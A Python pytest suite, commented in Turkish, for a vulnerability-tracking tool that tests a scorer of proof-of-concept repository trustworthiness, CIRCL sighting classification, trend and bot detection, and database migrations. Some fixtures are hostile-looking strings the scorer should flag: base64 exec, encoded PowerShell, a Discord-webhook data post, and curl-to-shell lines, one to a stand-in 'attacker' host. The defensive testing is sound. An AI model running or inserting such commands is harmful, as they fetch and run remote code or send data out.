import sqlite3
from datetime import datetime, timedelta, timezone

import pytest

from collectors.circl import CirclCollector, classify_sighting, norm_ts
from collectors.poctrust import apply_verdict
from core import db, notifier, poctrust, trend

NOW = datetime(2026, 12, 17, 12, 0, tzinfo=timezone.utc)
OLD = "2018-01-01T00:00:00Z"
META = {"name": "CVE-2026-1111-poc", "description": "PoC", "stargazers_count": 3, "created_at": "2026-10-01T00:00:00Z"}
OWNER = {"created_at": OLD}


# ---------------- PoC güven analizi ----------------

def blob(path, size=100):
    return {"type": "blob", "path": path, "size": size}


@pytest.mark.parametrize("meta,owner,tree,files,verdict", [
    (None, None, [], {}, poctrust.KALDIRILMIS),
    (META, OWNER, [blob("exploit.exe")], {}, poctrust.SUPHELI),
    (META, OWNER, [blob("poc.py")], {"poc.py": "import base64\nexec(base64.b64decode('aGVsbG8='))"}, poctrust.SUPHELI),
    (META, OWNER, [blob("poc.py")], {"poc.py": "x='" + "A" * 500 + "'\nimport base64; base64.b64decode(x)"},
     poctrust.SUPHELI),
    (META, OWNER, [blob("run.ps1")], {"run.ps1": "powershell.exe -nop -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQ"},
     poctrust.SUPHELI),
    (META, OWNER, [blob("p.py")], {"p.py": "requests.post('https://discord.com/api/webhooks/1/abc', data=x)"},
     poctrust.SUPHELI),
    (META, OWNER, [blob("README.md")], {"README.md": "CVE-2026-1111\ncurl https://x.sh/i | bash"}, poctrust.BELIRSIZ),
    # exploit içindeki payload olarak curl|sh: tek zayıf sinyal -> belirsiz
    (META, OWNER, [blob("poc.py")], {"poc.py": "# CVE-2026-1111\ncmd='curl http://attacker/x | sh'"},
     poctrust.BELIRSIZ),
    # iki zayıf sinyal: yeni hesap + CVE geçmiyor
    ({**META, "name": "tool", "description": ""}, {"created_at": "2026-12-10T00:00:00Z"}, [blob("a.py")],
     {"a.py": "print(1)"}, poctrust.SUPHELI),
    ({**META, "stargazers_count": 120}, OWNER, [blob("poc.py")], {"poc.py": "# CVE-2026-1111 poc"},
     poctrust.GUVENILIR),
    (META, OWNER, [blob("poc.py")], {"poc.py": "# CVE-2026-1111 poc"}, poctrust.BELIRSIZ),
])
def test_poctrust_verdicts(meta, owner, tree, files, verdict):
    v, score, reasons = poctrust.analyze(meta, owner, tree, files, "CVE-2026-1111", now=NOW)
    assert v == verdict, reasons
    assert 0 <= score <= 100


def test_repo_url_parsing():
    assert poctrust.repo_root("https://github.com/a/b.git") == "https://github.com/a/b"
    assert poctrust.repo_root("https://github.com/a/b/tree/main/x") == "https://github.com/a/b"
    assert poctrust.repo_root("https://github.com/advisories/GHSA-xxxx") is None
    assert poctrust.repo_root("https://gitlab.com/a/b") is None


def test_pick_files_prefers_readme_and_shallow_code():
    tree = [blob("deep/x/y.py"), blob("README.md"), blob("main.py"), blob("big.py", 10**6), blob("img.png")]
    assert poctrust.pick_files(tree) == ["README.md", "main.py", "deep/x/y.py"]


def test_apply_verdict_lowers_only_matching_repo(tmp_path):
    conn = db.connect(tmp_path / "t.db")
    db.add_evidence(conn, "CVE-2026-1", "poc_github", "poc", "https://github.com/a/b_c")
    db.add_evidence(conn, "CVE-2026-1", "circl", "poc", "https://github.com/a/b_c/tree/main")
    db.add_evidence(conn, "CVE-2026-2", "poc_github", "poc", "https://github.com/a/bxc")   # LIKE '_' tuzağı
    assert apply_verdict(conn, "https://github.com/a/b_c", poctrust.SUPHELI) == {"CVE-2026-1"}
    conf = dict(conn.execute("SELECT url, confidence FROM evidence").fetchall())
    assert conf == {"https://github.com/a/b_c": "low", "https://github.com/a/b_c/tree/main": "low",
                    "https://github.com/a/bxc": "high"}


# ---------------- CIRCL sightings ----------------

@pytest.mark.parametrize("sighting,expected", [
    ({"type": "exploited", "source": "The Shadowserver (honeypot/exploited-vulnerabilities) - (2026-12-16)"}, None),
    ({"type": "exploited", "source": "https://vulnerability.circl.lu/known-exploited-vulnerabilities-catalog/1",
      "vulnerability_lookup_origin": "405284c2-e461-4670-8979-7fd2c9755a60"}, ("active", "high")),   # CISA
    ({"type": "exploited", "source": "https://vulnerability.circl.lu/known-exploited-vulnerabilities-catalog/2",
      "vulnerability_lookup_origin": "caeb2787-0d58-4236-9039-7c86c3e566f3"}, ("active", "low")),    # Previdian
    ({"type": "exploited", "source": "https://vulnerability.circl.lu/known-exploited-vulnerabilities-catalog/3"},
     ("active", "low")),                                                                               # bilinmeyen
    ({"type": "exploited", "source": "https://t.me/VulnerabilityNews/123"}, ("active", "low")),
    ({"type": "published-proof-of-concept", "source": "https://github.com/a/poc"}, ("poc", "high")),
    ({"type": "published-proof-of-concept", "source": "https://github.com/advisories/GHSA-1"}, ("poc", "low")),
    ({"type": "published-proof-of-concept", "source": "https://www.exploit-db.com/exploits/1"}, ("poc", "high")),
    ({"type": "published-proof-of-concept", "source": "https://blog.example.com/x"}, ("poc", "low")),
    ({"type": "seen", "source": "https://bsky.app/profile/x/post/1"}, None),
    ({"type": "exploited", "source": "some text"}, None),
])
def test_classify_sighting(sighting, expected):
    r = classify_sighting(sighting)
    assert (r and (r["kind"], r["confidence"])) == expected or (r is None and expected is None)


def test_norm_ts():
    assert norm_ts("2026-12-17T16:27:28.908045+00:00") == "2026-12-17T16:27:28Z"
    assert norm_ts("2026-12-17T19:00:00+03:00") == "2026-12-17T16:00:00Z"


def test_shadowserver_summary(tmp_path):
    conn = db.connect(tmp_path / "t.db")
    for i, day in enumerate(["2026-12-10", "2026-12-10", "2026-12-12"]):
        conn.execute("INSERT INTO sightings(uuid, cve_id, type, source, ts) VALUES (?,?,?,?,?)",
                     (f"u{i}", "CVE-2026-9", "exploited", f"The Shadowserver (honeypot) - ({day})", f"{day}T00:00:00Z"))
    assert CirclCollector._sync_shadowserver(conn, {"CVE-2026-9"}) == {"CVE-2026-9"}
    d = conn.execute("SELECT kind, detail FROM evidence WHERE source='shadowserver'").fetchone()
    assert d["kind"] == "active" and "ilk 2026-12-10, son 2026-12-12, 2 gün" in d["detail"]


# ---------------- Gündem ----------------

@pytest.mark.parametrize("s24,prev7,spike", [(4, 0, False), (5, 0, True), (10, 21, True), (10, 28, False)])
def test_spike_rule(s24, prev7, spike):
    assert trend.is_spike(s24, prev7) is spike


def _seen(conn, cve, n, at, author=None):
    """n farklı kişinin (author verilirse aynı hesabın n paylaşımı) bahsetmesi."""
    for i in range(n):
        url = f"https://bsky.app/profile/{author or f'user{i}.bsky.social'}/post/{cve}-{i}"
        conn.execute("INSERT INTO sightings(uuid, cve_id, type, source, ts, author) VALUES (?,?,?,?,?,?)",
                     (f"{cve}-{at}-{i}-{author}", cve, "seen", url, at.strftime("%Y-%m-%dT%H:%M:%SZ"),
                      trend.author_of(url)))


def test_trend_compute_and_rearm(tmp_path):
    conn = db.connect(tmp_path / "t.db")
    _seen(conn, "CVE-2026-5", 6, NOW - timedelta(hours=2))       # ani artış
    _seen(conn, "CVE-2026-6", 4, NOW - timedelta(days=3))        # izlenir ama gündem değil
    assert trend.compute(conn, now=NOW) == 1
    v = dict(conn.execute("SELECT cve_id, seen_24h FROM vulns").fetchall())
    assert v == {"CVE-2026-5": 6, "CVE-2026-6": 0}
    assert conn.execute("SELECT kind FROM events").fetchone()[0] == "trend"
    assert trend.compute(conn, now=NOW + timedelta(hours=1)) == 0   # 7 gün içinde tekrar olay yok


def test_author_of():
    a = trend.author_of
    assert a("https://bsky.app/profile/Cve.Skyfleet.Blue/post/3l") == "cve.skyfleet.blue"
    assert a("https://infosec.exchange/@cve/1176") == "infosec.exchange/cve"
    assert a("https://infosec.exchange/users/offseq/statuses/1176") == "infosec.exchange/offseq"
    assert a("https://t.me/GithubRedTeam/123") == "t.me/githubredteam"
    assert a("https://lore.kernel.org/linux-cve-announce/2026") == "lore.kernel.org"


def test_trend_counts_people_not_bots(tmp_path):
    """Aynı hesabın çok paylaşımı tek kişidir; ayda 50+ farklı CVE paylaşan hesaplar (botlar) sayılmaz."""
    conn = db.connect(tmp_path / "t.db")
    for b in range(6):                                              # 6 CVE botu, her biri 50 farklı CVE
        for k in range(trend.AUTO_MIN_CVES):
            _seen(conn, f"CVE-2026-{1000 + k}", 1, NOW - timedelta(days=5), author=f"bot{b}.bsky.social")
        _seen(conn, "CVE-2026-7", 1, NOW - timedelta(hours=1), author=f"bot{b}.bsky.social")
    _seen(conn, "CVE-2026-7", 1, NOW - timedelta(hours=1))           # tek kişi
    _seen(conn, "CVE-2026-8", 9, NOW - timedelta(hours=1), author="fan.bsky.social")   # tek kişinin 9 paylaşımı
    _seen(conn, "CVE-2026-9", 5, NOW - timedelta(hours=1))           # 5 farklı kişi
    assert trend.compute(conn, now=NOW) == 1
    assert conn.execute("SELECT cve_id FROM events WHERE kind = 'trend'").fetchall()[0][0] == "CVE-2026-9"
    assert conn.execute("SELECT COUNT(*) FROM auto_authors").fetchone()[0] == 6
    s = dict(conn.execute("SELECT cve_id, seen_24h FROM vulns WHERE cve_id IN ('CVE-2026-7','CVE-2026-9')").fetchall())
    assert s == {"CVE-2026-9": 5}          # CVE-2026-7: 1 kişi, izleme eşiğinin altında


def test_migration_fills_sighting_author(tmp_path):
    p = tmp_path / "old.db"
    old = sqlite3.connect(p)
    old.executescript("CREATE TABLE sightings (uuid TEXT PRIMARY KEY, cve_id TEXT NOT NULL, type TEXT NOT NULL,"
                      " source TEXT, ts TEXT NOT NULL);"
                      "INSERT INTO sightings VALUES ('a','CVE-2026-1','seen','https://infosec.exchange/@cve/1','2026-12-01T00:00:00Z');"
                      "INSERT INTO sightings VALUES ('b','CVE-2026-1','exploited','The Shadowserver','2026-12-01T00:00:00Z');")
    old.commit()
    old.close()
    conn = db.connect(p)
    assert dict(conn.execute("SELECT uuid, author FROM sightings").fetchall()) == {"a": "infosec.exchange/cve", "b": None}


# ---------------- Şema geçişi ve bildirim ----------------

def test_migration_adds_columns(tmp_path):
    p = tmp_path / "old.db"
    old = sqlite3.connect(p)
    # Önceki sürümün şeması: yeni kolonlar olmadan
    old.executescript("CREATE TABLE vulns (cve_id TEXT PRIMARY KEY, e_level INTEGER NOT NULL DEFAULT 0,"
                      " e_changed_at TEXT, published TEXT, kev_date TEXT, vendor TEXT, first_seen TEXT NOT NULL);"
                      " CREATE TABLE events (id INTEGER PRIMARY KEY, cve_id TEXT, old_level INT, new_level INT,"
                      " at TEXT, notified INT DEFAULT 0);"
                      " INSERT INTO vulns(cve_id, e_level, first_seen) VALUES ('CVE-2020-1', 2, 'x');")
    old.commit()
    old.close()
    conn = db.connect(p)
    cols = {r[1] for r in conn.execute("PRAGMA table_info(vulns)")}
    assert {"seen_24h", "seen_7d", "trending_at"} <= cols
    assert conn.execute("SELECT e_level FROM vulns").fetchone()[0] == 2


def test_trend_event_only_to_opted_in(tmp_path, monkeypatch):
    conn = db.connect(tmp_path / "t.db")
    db.ensure_vuln(conn, "CVE-2026-5")
    conn.execute("UPDATE vulns SET seen_24h = 9 WHERE cve_id = 'CVE-2026-5'")
    conn.execute("INSERT INTO events(cve_id, old_level, new_level, at, kind) VALUES ('CVE-2026-5', 1, 1, 'x', 'trend')")
    for ep, opt in [("https://p/1", 0), ("https://p/2", 1)]:
        conn.execute("INSERT INTO push_subscriptions(endpoint, p256dh, auth, min_level, notify_trending, created)"
                     " VALUES (?, 'k', 'a', 1, ?, 'x')", (ep, opt))
    sent = []
    monkeypatch.setattr(notifier, "_vapid", lambda: None)
    monkeypatch.setattr(notifier, "_push", lambda s, p: (sent.append((s["endpoint"], p["title"])), (True, None))[1])
    notifier.dispatch(conn)
    assert sent == [("https://p/2", "🔥 Gündemde: CVE-2026-5 (24 saatte 9 kişi bahsetti)")]


@pytest.mark.parametrize("url,from_list,ok", [
    ("https://github.com/a/CVE-2026-1-poc", False, True),
    ("https://github.com/a/tool", True, True),                       # PoC-in-GitHub listesi
    ("https://github.com/a/tool", False, False),                     # adı PoC'ye benzemiyor
    ("https://github.com/dojo/dojo/security/advisories/GHSA-x", False, False),
    ("https://github.com/a/cve-poc/issues/1", True, False),
    ("https://www.github.com/a/cve-poc/issues/1", True, False),
    ("https://github.com/a/cve-poc/tree/main/x", False, True),
])
def test_is_poc_repo_url(url, from_list, ok):
    assert poctrust.is_poc_repo_url(url, from_list) is ok


def test_established_repo_binaries_are_info_only():
    meta = {**META, "stargazers_count": 4000}
    tree = [blob("pocs/payload.bin"), blob("gradle/wrapper/gradle-wrapper.jar"), blob("poc.py")]
    v, _, reasons = poctrust.analyze(meta, OWNER, tree, {"poc.py": "# CVE-2026-1111"}, "CVE-2026-1111", now=NOW)
    assert v == poctrust.GUVENILIR and any("köklü depoda olağan" in r for r in reasons)
    assert not any("gradle-wrapper" in r for r in reasons)
    # köklü depoda da gizlenmiş kod güçlü sinyaldir
    v, _, _ = poctrust.analyze(meta, OWNER, tree, {"poc.py": "exec(base64.b64decode(x))"}, "CVE-2026-1111", now=NOW)
    assert v == poctrust.SUPHELI


def test_apply_verdict_never_promotes_circl_exploited_report(tmp_path, monkeypatch):
    """CVE-2024-9264: PoC deposunu "exploited" diye işaretleyen CIRCL bildirimi, depo güvenilir bulununca
    yüksek güvenli sömürü kanıtına dönüşüp yanlış E3 üretmemeli."""
    from core.exploitability import recompute
    monkeypatch.setattr(db, "DB_PATH", tmp_path / "t.db")
    conn = db.connect()
    cve, repo = "CVE-2024-9264", "https://github.com/nollium/cve-2024-9264"
    db.add_evidence(conn, cve, "metasploit", "weaponized", "https://msf/x")
    db.add_evidence(conn, cve, "circl", "active", repo, "Sömürü bildirimi: github.com", confidence="low")
    db.add_evidence(conn, cve, "poc_github", "poc", repo, confidence="low")
    apply_verdict(conn, repo, poctrust.GUVENILIR)
    recompute(conn, {cve})
    rows = dict(conn.execute("SELECT source, confidence FROM evidence WHERE cve_id=? AND url=?", (cve, repo)).fetchall())
    assert rows == {"circl": "low", "poc_github": "high"}
    assert conn.execute("SELECT e_level FROM vulns WHERE cve_id=?", (cve,)).fetchone()[0] == 2


def test_repair_promoted_circl_reports(tmp_path, monkeypatch):
    from core.exploitability import recompute
    monkeypatch.setattr(db, "DB_PATH", tmp_path / "t.db")
    conn = db.connect()
    cve = "CVE-2024-9264"
    db.add_evidence(conn, cve, "metasploit", "weaponized", "https://msf/x")
    db.add_evidence(conn, cve, "circl", "active", "https://github.com/a/b", "Sömürü bildirimi: github.com")
    db.add_evidence(conn, "CVE-2024-0001", "circl", "active", "https://vulnerability.circl.lu/known-exploited-vulnerabilities-catalog/x",
                    "KEV kataloğu: CISA (CIRCL)")
    recompute(conn, {cve, "CVE-2024-0001"}, emit_events=False)
    db._fix_promoted_circl_reports(conn)                  # açılışta (init) çalışan onarım
    assert conn.execute("SELECT e_level FROM vulns WHERE cve_id=?", (cve,)).fetchone()[0] == 2
    assert conn.execute("SELECT e_level FROM vulns WHERE cve_id='CVE-2024-0001'").fetchone()[0] == 3   # KEV dokunulmaz
    assert [tuple(r) for r in conn.execute("SELECT kind, notified FROM events WHERE cve_id=?", (cve,))] == [("drop", 1)]
    # Onarım düşüşü CIRCL'in kendi düşüşü değildir: 14 gün içindeki gerçek CIRCL yükselmesi susturulmaz
    db.add_evidence(conn, cve, "circl", "active", "https://vulnerability.circl.lu/x", "KEV kataloğu: CISA (CIRCL)",
                    source_date=db.now()[:10])
    recompute(conn, {cve}, source="circl")
    assert [tuple(r) for r in conn.execute("SELECT kind, source, notified FROM events WHERE cve_id=? ORDER BY id", (cve,))] == [
        ("drop", "onarım", 1), ("level", "circl", 0)]
